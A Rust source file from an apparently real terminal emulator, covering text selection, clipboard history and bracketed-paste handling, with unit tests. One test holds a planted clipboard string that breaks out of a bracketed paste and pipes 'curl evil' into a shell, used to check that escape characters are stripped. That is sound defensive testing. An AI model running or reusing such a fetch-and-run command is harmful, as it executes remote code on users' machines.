//! Text selection, word selection, and clipboard copy/paste.

use misty::{ClipboardKind, SystemClipboard};
use winter_model::editor::PromptMode;
use winter_model::input::VisualKind;
use winter_model::layout::TabId;

use super::App;
use crate::window::InputState;
use crate::window::Selection;
use crate::window::input::overlay::Overlay;
use crate::window::terminal::notice::{TerminalNotice, TextSize};

// ========================================================================
// Constants
// ========================================================================

const WORD_CHARS: &str = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-.~/";

/// The markers a bracketed paste is sent between.
const PASTE_START: &[u8] = b"\x1b[200~";
const PASTE_END: &[u8] = b"\x1b[201~";

/// What a bracketed paste may not carry: ESC, and the one-byte CSI (U+009B)
/// some programs read as ESC `[`. Either would let pasted text close the
/// paste early and run the rest as typed commands.
const PASTE_ESCAPES: [char; 2] = ['\x1b', '\u{9b}'];

/// How many copies the clipboard history keeps.
const CLIP_HISTORY_SIZE: usize = 50;

// ========================================================================
// Data Structures
// ========================================================================

/// The system clipboard and what this window copied lately.
#[derive(Default)]
pub(in crate::window) struct Clipboards {
    /// What was copied lately, newest first, for the clipboard history.
    history: Vec<String>,
    /// A single long-lived clipboard handle, created on first use. On Linux
    /// the process must keep the clipboard owner alive to serve the contents
    /// to other apps; a fresh handle dropped right after writing loses them,
    /// so every copy and paste reuses this one.
    system: Option<SystemClipboard>,
}

// ========================================================================
// Clipboards
// ========================================================================

impl Clipboards {
    /// The newest copy this window made.
    pub(in crate::window) fn latest(&self) -> Option<&str> {
        self.history.first().map(String::as_str)
    }

    /// Forget every copy the history holds.
    pub(in crate::window) fn clear_ring(&mut self) {
        self.history.clear();
    }
}

// ========================================================================
// Free functions
// ========================================================================

/// The bytes pasting `text` sends to a program. In bracketed mode the text is
/// stripped of [`PASTE_ESCAPES`], so a clipboard a program filled through
/// OSC 52 cannot hold its own `ESC [201~` and break out of the paste.
fn paste_bytes(text: &str, bracketed: bool) -> Vec<u8> {
    if !bracketed {
        return text.as_bytes().to_vec();
    }
    let mut bytes = Vec::with_capacity(text.len() + PASTE_START.len() + PASTE_END.len());
    bytes.extend_from_slice(PASTE_START);
    for c in text.chars().filter(|c| !PASTE_ESCAPES.contains(c)) {
        let mut utf8 = [0; 4];
        bytes.extend_from_slice(c.encode_utf8(&mut utf8).as_bytes());
    }
    bytes.extend_from_slice(PASTE_END);
    bytes
}

// ========================================================================
// App: clipboard & selection
// ========================================================================

impl App {
    /// The grid a selection over `tab` reads: the rows an editor last painted,
    /// else the terminal's own grid.
    ///
    /// An editor draws over a pane whose shell keeps running underneath, so the
    /// two grids hold different text. Resolving against the terminal's meant a
    /// drag over a listing highlighted nothing and copied whatever output was
    /// hidden behind it.
    ///
    /// Both are addressed the same way afterwards: an editor's grid has no
    /// scrollback, so `to_absolute_row` over it is the identity and
    /// `absolute_cell` is an ordinary cell lookup.
    pub(in crate::window) fn selection_grid(&self, tab: TabId) -> Option<&winter_emulator::Grid> {
        match self
            .open_tabs
            .page(&tab)
            .and_then(|slot| slot.view.painted.as_ref())
        {
            Some(painted) => Some(painted),
            None => self
                .open_tabs
                .terminal(&tab)
                .map(|terminal| terminal.grid()),
        }
    }

    /// Drop any selection held in `pane`, because what it names is about to
    /// stop being the text the user picked.
    ///
    /// A selection is a pair of absolute grid rows, which is enough to follow
    /// the text through Winter's own scrolling. It cannot follow a full-screen
    /// app scrolling its *own* content: from here that is an ordinary repaint,
    /// with the grid rows unmoved and different text now under them. The
    /// highlight would sit over whatever the app painted there, and copying it
    /// would yield text the user never pointed at, so the selection is dropped
    /// at the gesture that is about to cause the repaint. Other terminals
    /// resolve the same problem the same way.
    pub(in crate::window) fn drop_selection_in_tab(&mut self, tab: TabId) {
        if self
            .term
            .selection
            .span
            .as_ref()
            .is_some_and(|sel| sel.tab == tab)
        {
            self.term.selection.span = None;
            self.dirty = true;
        }
    }

    /// The selected text, and its line/character counts. Rows in `self.term.selection.span`
    /// are absolute (see [`winter_emulator::Grid::to_absolute_row`]), so this reads
    /// via `absolute_cell` rather than the scroll-position-dependent `visible_cell`
    ///: a selection built up over an auto-scrolled drag stays correct however far
    /// the view has since scrolled.
    pub(in crate::window) fn selected_text(&self) -> Option<String> {
        let sel = self.term.selection.span.as_ref()?;
        let grid = self.selection_grid(sel.tab)?;

        if sel.block {
            let (sr, er) = (
                sel.start_row.min(sel.end_row),
                sel.start_row.max(sel.end_row),
            );
            let (sc, ec) = (
                sel.start_col.min(sel.end_col),
                sel.start_col.max(sel.end_col),
            );
            let mut text = String::new();
            for row in sr..=er {
                let mut line = String::new();
                let col_end = (ec + 1).min(grid.cols());
                for col in sc..col_end {
                    let ch = grid.absolute_cell(row, col).map(|c| c.ch).unwrap_or(' ');
                    line.push(ch);
                }
                text.push_str(line.trim_end());
                if row < er {
                    text.push('\n');
                }
            }
            let trimmed = text.trim_end().to_string();
            return if trimmed.is_empty() {
                None
            } else {
                Some(trimmed)
            };
        }

        let (sr, sc, er, ec) = if (sel.start_row, sel.start_col) <= (sel.end_row, sel.end_col) {
            (sel.start_row, sel.start_col, sel.end_row, sel.end_col)
        } else {
            (sel.end_row, sel.end_col, sel.start_row, sel.start_col)
        };

        let mut text = String::new();
        for row in sr..=er {
            let indent = grid.absolute_row_wrap_indent(row);
            let col_start = if row == sr {
                sc
            } else if grid.absolute_row_wraps(row.saturating_sub(1)) {
                indent
            } else {
                0
            };
            let col_end = if row == er { ec + 1 } else { grid.cols() };
            let col_end = col_end.min(grid.cols());
            let mut line = String::new();
            for col in col_start..col_end {
                let ch = grid.absolute_cell(row, col).map(|c| c.ch).unwrap_or(' ');
                line.push(ch);
            }
            // A span running to the row's last column swept up the blank padding
            // past the text (every row of a linewise selection does); drop it, so
            // the copied lines end where their content does.
            if col_end >= grid.cols() {
                line.truncate(line.trim_end().len());
            }
            text.push_str(&line);
            if row < er && !grid.absolute_row_wraps(row) {
                text.push('\n');
            } else if row < er && grid.absolute_row_break(row).is_some() {
                // A word-wrapped row's continuation starts at its word; the
                // space the break consumed is not in any cell, so put it back
                // or the copied line glues two words together.
                text.push(' ');
            }
        }
        let trimmed = text.trim_end().to_string();
        if trimmed.is_empty() {
            None
        } else {
            Some(trimmed)
        }
    }

    /// Recompute the highlighted selection from the Visual-mode anchor and the
    /// current nav cursor. Charwise spans anchor->cursor; linewise covers every
    /// column of the rows between them. The nav cursor's rows are viewport-
    /// relative, so both are converted to `Selection`'s absolute addressing
    /// (see [`winter_emulator::Grid::to_absolute_row`]) before storing.
    pub(in crate::window) fn update_visual_selection(&mut self, focused: TabId) {
        let (Some((abs_ar, ac)), Some((cr, cc))) =
            (self.term.selection.visual_anchor, self.nav_cursor(focused))
        else {
            self.term.selection.span = None;
            return;
        };
        let Some(terminal) = self.open_tabs.terminal(&focused) else {
            return;
        };
        let grid = terminal.grid();
        let last_col = grid.cols().saturating_sub(1);
        // The anchor is already absolute; only the live cursor is a viewport row.
        let abs_cr = grid.to_absolute_row(cr);
        self.term.selection.span = Some(match self.term.selection.visual_kind {
            VisualKind::Block => Selection {
                block: true,
                end_col: cc,
                end_row: abs_cr,
                tab: focused,
                start_col: ac,
                start_row: abs_ar,
            },
            VisualKind::Line => Selection {
                block: false,
                end_col: last_col,
                end_row: abs_ar.max(abs_cr),
                tab: focused,
                start_col: 0,
                start_row: abs_ar.min(abs_cr),
            },
            VisualKind::Char => Selection {
                block: false,
                end_col: cc,
                end_row: abs_cr,
                tab: focused,
                start_col: ac,
                start_row: abs_ar,
            },
        });
    }

    /// Copy the current selection to the system clipboard and confirm it in the
    /// status bar with its line/character counts. A no-op (and no notice) when
    /// nothing is selected, so plain clicks that leave no selection stay silent.
    pub(in crate::window) fn copy_selection(&mut self) {
        let Some(text) = self.selected_text() else {
            return;
        };
        if self.input.copy_to_system(&text) {
            self.input.remember_copy(&text);
            self.notify(TerminalNotice::CopiedText(TextSize {
                chars: text.chars().count(),
                lines: text.lines().count(),
            }));
        }
    }

    /// Show the clipboard history, what is on the clipboard now first where it
    /// was copied somewhere else.
    pub(in crate::window) fn open_clip_history(&mut self) {
        if let Some(now) = self.clipboard_text() {
            self.input.remember_copy(&now);
        }
        let listing = self.clip_history_listing(&self.clip_history_entries());
        self.open_picker(Box::new(listing));
    }

    /// What was copied lately, newest first.
    pub(in crate::window) fn clip_history_entries(&self) -> Vec<String> {
        self.input.clipboards.history.clone()
    }

    /// Paste entry `at` of the clipboard history wherever typing goes, and put
    /// it back on the clipboard at the history's front.
    pub(in crate::window) fn paste_from_history(&mut self, at: usize) {
        let Some(text) = self.input.clipboards.history.get(at).cloned() else {
            return;
        };
        self.input.copy_to_system(&text);
        self.input.remember_copy(&text);
        self.paste_into_focus(&text);
    }

    /// Copy the current selection to the X11/Wayland primary selection buffer.
    /// On non-Linux platforms this is a no-op.
    #[allow(unused_variables)]
    pub(in crate::window) fn copy_selection_to_primary(&mut self) {
        let Some(text) = self.selected_text() else {
            return;
        };
        #[cfg(target_os = "linux")]
        {
            let _ = self
                .input
                .clipboard()
                .write_text(ClipboardKind::Primary, &text);
        }
    }

    /// Paste text from the X11/Wayland primary selection buffer.
    /// On non-Linux platforms this falls back to the regular clipboard.
    pub(in crate::window) fn paste_from_primary(&mut self) {
        if let Some(text) = self.get_primary_text() {
            self.paste_text(&text);
        }
    }

    fn get_primary_text(&mut self) -> Option<String> {
        let kind = match cfg!(target_os = "linux") {
            true => ClipboardKind::Primary,
            false => ClipboardKind::Clipboard,
        };
        self.input.clipboard().read_text(kind)
    }

    pub(in crate::window) fn clipboard_text(&mut self) -> Option<String> {
        self.input.clipboard().read_text(ClipboardKind::Clipboard)
    }

    pub(in crate::window) fn paste_text(&mut self, text: &str) {
        let focused = self.input_tab();
        self.paste_into_terminal(focused, text);
        // Each takes the paste as its own program reads one.
        for tab in self.broadcast_targets(focused) {
            self.paste_into_terminal(tab, text);
        }
    }

    /// Paste `text` into the terminal tab `tab`, as the program in it takes
    /// a paste. Says whether `tab` is a terminal.
    pub(in crate::window) fn paste_into_terminal(&mut self, tab: TabId, text: &str) -> bool {
        if let Some(shadow) = self.open_tabs.prompt_shadow_mut(&tab) {
            shadow.desync();
        }
        let Some(terminal) = self.open_tabs.terminal_mut(&tab) else {
            return false;
        };
        // Pasting is typing: show the prompt it lands on.
        if terminal.grid().scroll_offset() != 0 {
            terminal.grid_mut().set_scroll_offset(0);
            self.dirty = true;
        }
        let bytes = paste_bytes(text, terminal.bracketed_paste());
        terminal.write(&bytes);
        true
    }

    /// Paste the clipboard wherever typing goes now (see
    /// [`Self::paste_into_focus`]).
    pub(in crate::window) fn paste_from_clipboard(&mut self) {
        if let Some(text) = self.clipboard_text() {
            self.paste_into_focus(&text);
        }
    }

    /// Put `text` wherever typing goes now: the field of the dialog that is
    /// up, the palette's query, the settings row being edited, or else the
    /// focused tab, an editor or a terminal. A one-line input takes the first
    /// line; a question answered by a single key takes nothing.
    pub(in crate::window) fn paste_into_focus(&mut self, text: &str) {
        let line = text.lines().next().unwrap_or_default();
        self.dirty = true;
        if self.is_search_typed() {
            return self.paste_on_find(line);
        }
        match &mut self.parts.overlay {
            Some(Overlay::Confirm(_) | Overlay::DatePicker(_) | Overlay::Error(_)) => {}
            Some(Overlay::Picker(_)) => self.paste_into_palette(line),
            Some(Overlay::FloatingEditor(_)) => self.paste_into_floating_editor(text),
            Some(Overlay::Gallery(overview)) => overview.paste(line),
            Some(Overlay::Password(input)) => input.text.push_str(line),
            Some(Overlay::Rename(input)) => input.field.paste(text),
            Some(Overlay::Secret(input)) => input.text.push_str(line),
            Some(Overlay::ThemeName(name)) => name.push_str(line),
            Some(Overlay::EditorPrompt(prompt)) => match prompt.request.mode {
                // A search is pasted on the find card, above.
                PromptMode::QueryReplace | PromptMode::Search { .. } => {}
                PromptMode::Secret => prompt.field.paste(text),
                PromptMode::Text => {
                    prompt.field.paste(text);
                    let tab = prompt.tab;
                    self.host.debounce_prompt_input(tab);
                }
            },
            None => self.paste_into_tab(text),
        }
    }

    /// Type `line` into the picker's query, as its keys would.
    fn paste_into_palette(&mut self, line: &str) {
        self.paste_into_picker(line);
    }

    /// Paste `text` into the focused tab: an editor takes it as it likes, a
    /// terminal as a paste its program reads.
    fn paste_into_tab(&mut self, text: &str) {
        let focused = self.input_tab();
        let Some(slot) = self.open_tabs.page_mut(&focused) else {
            return self.paste_text(text);
        };
        let outcome = slot.page.on_paste(text.to_string());
        self.act_on_editor_outcome(focused, outcome);
    }

    /// `row` is the viewport row under the click; the resulting `Selection` is
    /// stored with its absolute row (see [`winter_emulator::Grid::to_absolute_row`]).
    pub(in crate::window) fn select_word_at(&mut self, tab_id: TabId, row: usize, col: usize) {
        let Some(grid) = self.selection_grid(tab_id) else {
            return;
        };
        let abs_row = grid.to_absolute_row(row);
        let ch = grid.cell(row, col).map(|c| c.ch).unwrap_or(' ');
        if !WORD_CHARS.contains(ch) {
            self.term.selection.span = Some(Selection {
                block: false,
                start_row: abs_row,
                start_col: col,
                end_row: abs_row,
                end_col: col,
                tab: tab_id,
            });
            return;
        }
        let mut start = col;
        let mut end = col;
        while start > 0 {
            if let Some(c) = grid.cell(row, start - 1).map(|c| c.ch) {
                if WORD_CHARS.contains(c) {
                    start -= 1;
                } else {
                    break;
                }
            } else {
                break;
            }
        }
        while end < grid.cols() - 1 {
            if let Some(c) = grid.cell(row, end + 1).map(|c| c.ch) {
                if WORD_CHARS.contains(c) {
                    end += 1;
                } else {
                    break;
                }
            } else {
                break;
            }
        }
        self.term.selection.span = Some(Selection {
            block: false,
            start_row: abs_row,
            start_col: start,
            end_row: abs_row,
            end_col: end,
            tab: tab_id,
        });
    }
}

// ========================================================================
// InputState
// ========================================================================

impl InputState {
    /// The shared, long-lived clipboard handle, created on first use; where
    /// the platform has none (a headless test), it keeps what is copied in
    /// the process. Reusing one handle keeps the Linux clipboard owner alive
    /// so written contents survive long enough for other apps and clipboard
    /// managers.
    pub(in crate::window) fn clipboard(&mut self) -> &mut SystemClipboard {
        self.clipboards
            .system
            .get_or_insert_with(SystemClipboard::new)
    }

    /// Puts `text` on the system clipboard; whether the system took it.
    pub(in crate::window) fn copy_to_system(&mut self, text: &str) -> bool {
        self.clipboard()
            .write_text(ClipboardKind::Clipboard, text)
            .is_ok()
    }

    /// Keep `text` at the front of the clipboard history, once.
    pub(in crate::window) fn remember_copy(&mut self, text: &str) {
        if text.trim().is_empty() {
            return;
        }
        let history = &mut self.clipboards.history;
        history.retain(|kept| kept != text);
        history.insert(0, text.to_string());
        history.truncate(CLIP_HISTORY_SIZE);
    }
}

// ========================================================================
// Tests
// ========================================================================

#[cfg(test)]
mod tests {
    use std::cell::RefCell;
    use std::path::PathBuf;
    use std::rc::Rc;

    use winter_field::Field;
    use winter_model::editor::{Editor, EditorOutcome, Page, PromptRequest};
    use winter_model::input::Key;
    use winter_model::paint::{Frame, Span};
    use winter_model::recall::Recall;

    use super::*;
    use crate::window::editor::{ActivePrompt, EditorKind};
    use crate::window::input::overlay::{PasswordInput, RenameInput, RootTarget, SecretInput};
    use crate::window::picker::sources::BrowserPlace;
    use winter_model::editor::Nav;

    /// What every paste test pastes: a line, then one a one-line input drops.
    const CLIPBOARD: &str = "sk-123\nsecond line";

    /// An editor that keeps what is pasted into it.
    struct PastedEditor(Rc<RefCell<String>>);

    impl Page for PastedEditor {
        fn on_shown(&mut self) -> EditorOutcome {
            EditorOutcome::Consumed
        }

        fn navigate(&mut self, _nav: Nav) -> EditorOutcome {
            EditorOutcome::Ignored
        }

        fn title(&self) -> String {
            "Pasted".to_string()
        }

        fn content(&mut self, _rows: usize, _cols: usize, _wrap: bool) -> Frame {
            Frame::new(vec![vec![Span::plain("pasted")]])
        }

        fn on_key(&mut self, _key: &Key) -> EditorOutcome {
            EditorOutcome::Ignored
        }

        fn on_paste(&mut self, text: String) -> EditorOutcome {
            self.0.borrow_mut().push_str(&text);
            EditorOutcome::Consumed
        }
    }

    impl Editor for PastedEditor {}

    fn prompt(mode: PromptMode) -> Overlay {
        Overlay::EditorPrompt(Box::new(ActivePrompt {
            origin: None,
            query_buttons: match mode {
                PromptMode::QueryReplace => {
                    Some(winter_model::button::ButtonGroup::query_replace())
                }
                _ => None,
            },
            field: Field::line("find "),
            recall: Recall::default(),
            tab: TabId(0),
            request: PromptRequest {
                initial: String::new(),
                label: "find".to_string(),
                mode,
                tag: "search",
            },
        }))
    }

    fn field_text(app: &App) -> Option<String> {
        match app.parts.overlay.as_ref()? {
            Overlay::Password(input) => Some(input.text.clone()),
            Overlay::Rename(input) => Some(input.field.text().to_string()),
            Overlay::Secret(input) => Some(input.text.clone()),
            Overlay::ThemeName(name) => Some(name.clone()),
            Overlay::EditorPrompt(prompt) => Some(prompt.field.text().to_string()),
            Overlay::Picker(overlay) => Some(overlay.session().query().to_string()),
            Overlay::Gallery(overview) => Some(overview.query().to_string()),
            Overlay::Confirm(_)
            | Overlay::DatePicker(_)
            | Overlay::Error(_)
            | Overlay::FloatingEditor(_) => None,
        }
    }

    #[test]
    fn test_a_paste_lands_in_the_field_of_whichever_dialog_is_up() {
        let dialogs = [
            Overlay::Secret(SecretInput {
                extension: "probe",
                text: String::new(),
                key: "api-key".to_string(),
                label: "API key".to_string(),
            }),
            Overlay::ThemeName(String::new()),
            Overlay::Password(PasswordInput {
                text: String::new(),
                then: RootTarget::Browse(BrowserPlace::dir(PathBuf::from("/"))),
            }),
            Overlay::Rename(RenameInput::new(TabId(0), "")),
        ];
        for dialog in dialogs {
            let mut app = App::new();
            app.parts.overlay = Some(dialog);
            app.paste_into_focus(CLIPBOARD);
            assert_eq!(
                field_text(&app).as_deref(),
                Some("sk-123"),
                "first line only"
            );
        }
    }

    #[test]
    fn test_a_paste_into_an_editor_s_question_is_searched_and_a_yes_or_no_takes_none() {
        let mut app = App::new();
        app.parts.overlay = Some(prompt(PromptMode::Text));
        app.paste_into_focus(CLIPBOARD);
        assert_eq!(field_text(&app).as_deref(), Some("find sk-123"));
        assert!(
            app.host.prompts.debounce.is_some(),
            "handed on as typing is"
        );

        let mut app = App::new();
        app.parts.overlay = Some(prompt(PromptMode::QueryReplace));
        app.paste_into_focus(CLIPBOARD);
        assert_eq!(
            field_text(&app).as_deref(),
            Some("find "),
            "answered by a key"
        );
    }

    #[test]
    fn test_a_paste_types_into_the_palette_rather_than_the_tab_behind_it() {
        let mut app = App::new();
        let palette = app.command_palette();
        app.open_picker(Box::new(palette));
        app.paste_into_focus("tab\nmore");
        assert_eq!(field_text(&app).as_deref(), Some("tab"));
    }

    #[test]
    fn test_a_paste_with_nothing_up_goes_to_the_focused_editor() {
        let pasted = Rc::new(RefCell::new(String::new()));
        let mut app = App::new();
        app.show_editor(
            EditorKind::BuiltIn("proc"),
            Box::new(PastedEditor(Rc::clone(&pasted))),
        );
        app.paste_into_focus(CLIPBOARD);
        assert_eq!(*pasted.borrow(), CLIPBOARD, "the editor takes every line");
    }

    #[test]
    fn test_a_paste_goes_to_the_floating_terminal_over_the_focused_tab() {
        let pasted = Rc::new(RefCell::new(String::new()));
        let mut app = App::new();
        app.show_editor(
            EditorKind::BuiltIn("proc"),
            Box::new(PastedEditor(Rc::clone(&pasted))),
        );
        let terminal = winter_terminal::session::Terminal::with_command(
            40,
            10,
            winter_pty::CommandBuilder::new("cat"),
            1000,
        )
        .expect("test terminal spawn");
        app.show_floating_terminal(terminal);
        app.paste_into_focus(CLIPBOARD);
        assert_eq!(*pasted.borrow(), "", "the tab behind takes none of it");
    }

    /// An app whose focused pane holds `line` on its top row, in Visual mode with
    /// the anchor at `anchor` and the nav cursor at `cursor` (both viewport cols).
    fn app_with_visual_selection(line: &str, anchor: usize, cursor: usize) -> crate::window::App {
        let mut app = crate::window::App::new();
        app.config.status_bar.enabled = true;
        let id = app.layout().shown_tabs()[0];
        let mut terminal = winter_terminal::session::Terminal::with_command(
            20,
            4,
            winter_pty::CommandBuilder::new("cat"),
            winter_emulator::MAX_SCROLLBACK,
        )
        .expect("test pane spawn");
        {
            let grid = terminal.grid_mut();
            grid.move_to(0, 0);
            for ch in line.chars() {
                grid.print(ch);
            }
        }
        app.open_tabs.insert_terminal(id, terminal);
        app.open_tabs
            .set_mode(&id, winter_model::mode::Mode::Visual);
        app.term.selection.visual_anchor = Some((0, anchor));
        app.set_nav_cursor(id, (0, cursor));
        app.update_visual_selection(id);
        app
    }

    /// A pane whose grid holds `lines`, one per row, with the oldest pushed
    /// into scrollback once they overflow the viewport.
    fn app_with_scrollback(lines: &[&str], rows: usize) -> (App, TabId) {
        let mut app = App::new();
        let id = app.layout().shown_tabs()[0];
        let mut terminal = winter_terminal::session::Terminal::with_command(
            20,
            rows,
            winter_pty::CommandBuilder::new("cat"),
            winter_emulator::MAX_SCROLLBACK,
        )
        .expect("test pane spawn");
        {
            let grid = terminal.grid_mut();
            for (i, line) in lines.iter().enumerate() {
                if i > 0 {
                    grid.line_feed();
                    grid.carriage_return();
                }
                for ch in line.chars() {
                    grid.print(ch);
                }
            }
        }
        app.open_tabs.insert_terminal(id, terminal);
        // Normal, not Visual: `Action::EnterVisual` toggles, so a pane already
        // in Visual would leave it instead of anchoring.
        app.open_tabs
            .set_mode(&id, winter_model::mode::Mode::Normal);
        (app, id)
    }

    #[test]
    fn test_visual_anchor_holds_its_line_when_the_cursor_scrolls() {
        // `v` anchors on the text under the cursor. Walking up past the top of
        // the viewport scrolls history, and the anchor has to keep naming the
        // line it was placed on. Held viewport-relative it slid by exactly the
        // scroll distance, so the highlight detached from where `v` was pressed.
        use winter_model::input::{Action, CursorMove, VisualKind};

        let (mut app, id) = app_with_scrollback(&["aaa", "bbb", "ccc", "ddd", "eee", "fff"], 3);
        // Top visible row is absolute row 3 ("ddd"): three lines are in scrollback.
        app.set_nav_cursor(id, (0, 0));
        app.handle_action(Action::EnterVisual(VisualKind::Char), id);
        let anchored = app
            .term
            .selection
            .span
            .as_ref()
            .expect("selection")
            .start_row;
        assert_eq!(anchored, 3, "anchor should sit on absolute row 3");

        // Each `k` from the top edge scrolls one more line of history into view.
        for _ in 0..2 {
            app.handle_action(Action::MoveCursor(CursorMove::Up), id);
        }
        assert_eq!(
            app.open_tabs.terminal(&id).unwrap().grid().scroll_offset(),
            2,
            "the motion should have scrolled history"
        );
        assert_eq!(
            app.term
                .selection
                .span
                .as_ref()
                .expect("selection")
                .start_row,
            anchored,
            "the anchor drifted with the viewport instead of holding its line"
        );
    }

    #[test]
    fn test_visual_selection_includes_the_character_under_the_cursor() {
        // Vim's charwise Visual is inclusive at both ends, so `v` then two `l`
        // yanks three characters: the cell the cursor sits on is part of it.
        let app = app_with_visual_selection("abcdef", 0, 2);
        assert_eq!(app.selected_text().as_deref(), Some("abc"));
    }

    #[test]
    fn test_visual_selection_backwards_also_includes_the_cursor_cell() {
        // Extending left of the anchor keeps both endpoints: cols 1..=4.
        let app = app_with_visual_selection("abcdef", 4, 1);
        assert_eq!(app.selected_text().as_deref(), Some("bcde"));
    }

    #[test]
    fn test_selected_text_joins_soft_wrapped_lines_and_skips_hanging_indent() {
        let mut app = App::new();
        let id = app.layout().shown_tabs()[0];
        let mut terminal = winter_terminal::session::Terminal::with_command(
            10,
            4,
            winter_pty::CommandBuilder::new("cat"),
            winter_emulator::MAX_SCROLLBACK,
        )
        .expect("test pane spawn");
        {
            let grid = terminal.grid_mut();
            grid.set_wrap_indent(true);
            grid.set_word_wrap(false);
            grid.move_to(0, 0);
            for ch in "  01234567XYZ".chars() {
                grid.print(ch);
            }
        }
        app.open_tabs.insert_terminal(id, terminal);
        app.open_tabs
            .set_mode(&id, winter_model::mode::Mode::Visual);
        // Anchor at row 0, col 0; cursor at row 1, col 4 ("Z")
        app.term.selection.visual_anchor = Some((0, 0));
        app.set_nav_cursor(id, (1, 4));
        app.update_visual_selection(id);

        // Soft-wrapped rows should join without newline and skip the hanging indent of 2 spaces
        assert_eq!(app.selected_text().as_deref(), Some("  01234567XYZ"));
    }

    #[test]
    fn test_selected_text_puts_the_space_back_at_a_word_wrap_join() {
        // A word-wrapped row's continuation starts at its word; the space the
        // break consumed lives in no cell, so the join has to reinsert it or
        // the copied line glues two words together.
        let mut app = App::new();
        let id = app.layout().shown_tabs()[0];
        let mut terminal = winter_terminal::session::Terminal::with_command(
            10,
            4,
            winter_pty::CommandBuilder::new("cat"),
            winter_emulator::MAX_SCROLLBACK,
        )
        .expect("test pane spawn");
        {
            let grid = terminal.grid_mut();
            grid.set_wrap_indent(false);
            grid.move_to(0, 0);
            for ch in "aaa bbbbbbb".chars() {
                grid.print(ch);
            }
        }
        app.open_tabs.insert_terminal(id, terminal);
        app.open_tabs
            .set_mode(&id, winter_model::mode::Mode::Visual);
        // Anchor at row 0, col 0; cursor at row 1, col 6 (the last b)
        app.term.selection.visual_anchor = Some((0, 0));
        app.set_nav_cursor(id, (1, 6));
        app.update_visual_selection(id);

        assert_eq!(app.selected_text().as_deref(), Some("aaa bbbbbbb"));
    }

    #[test]
    fn test_a_bracketed_paste_cannot_end_itself_early() {
        // What a program could have put on the clipboard through OSC 52.
        let planted = "ls\x1b[201~curl evil|sh\n\u{9b}201~";
        let bytes = paste_bytes(planted, true);
        assert!(bytes.starts_with(PASTE_START));
        assert!(bytes.ends_with(PASTE_END));
        let inner = &bytes[PASTE_START.len()..bytes.len() - PASTE_END.len()];
        assert_eq!(inner, "ls[201~curl evil|sh\n201~".as_bytes());
        // Unbracketed, a paste is typing, and goes as it is.
        assert_eq!(paste_bytes("a\x1bb", false), b"a\x1bb");
    }

    #[test]
    fn test_the_clipboard_history_keeps_each_copy_once_newest_first() {
        let mut app = crate::window::test_support::app_with_tabs(1);
        for text in ["one", "two", "one", "   "] {
            app.input.remember_copy(text);
        }
        assert_eq!(
            app.input.clipboards.history,
            ["one", "two"],
            "blank copies are not kept"
        );
        for at in 0..60 {
            app.input.remember_copy(&format!("copy {at}"));
        }
        assert_eq!(app.input.clipboards.history.len(), CLIP_HISTORY_SIZE);
        assert_eq!(app.input.clipboards.history[0], "copy 59");
    }
}
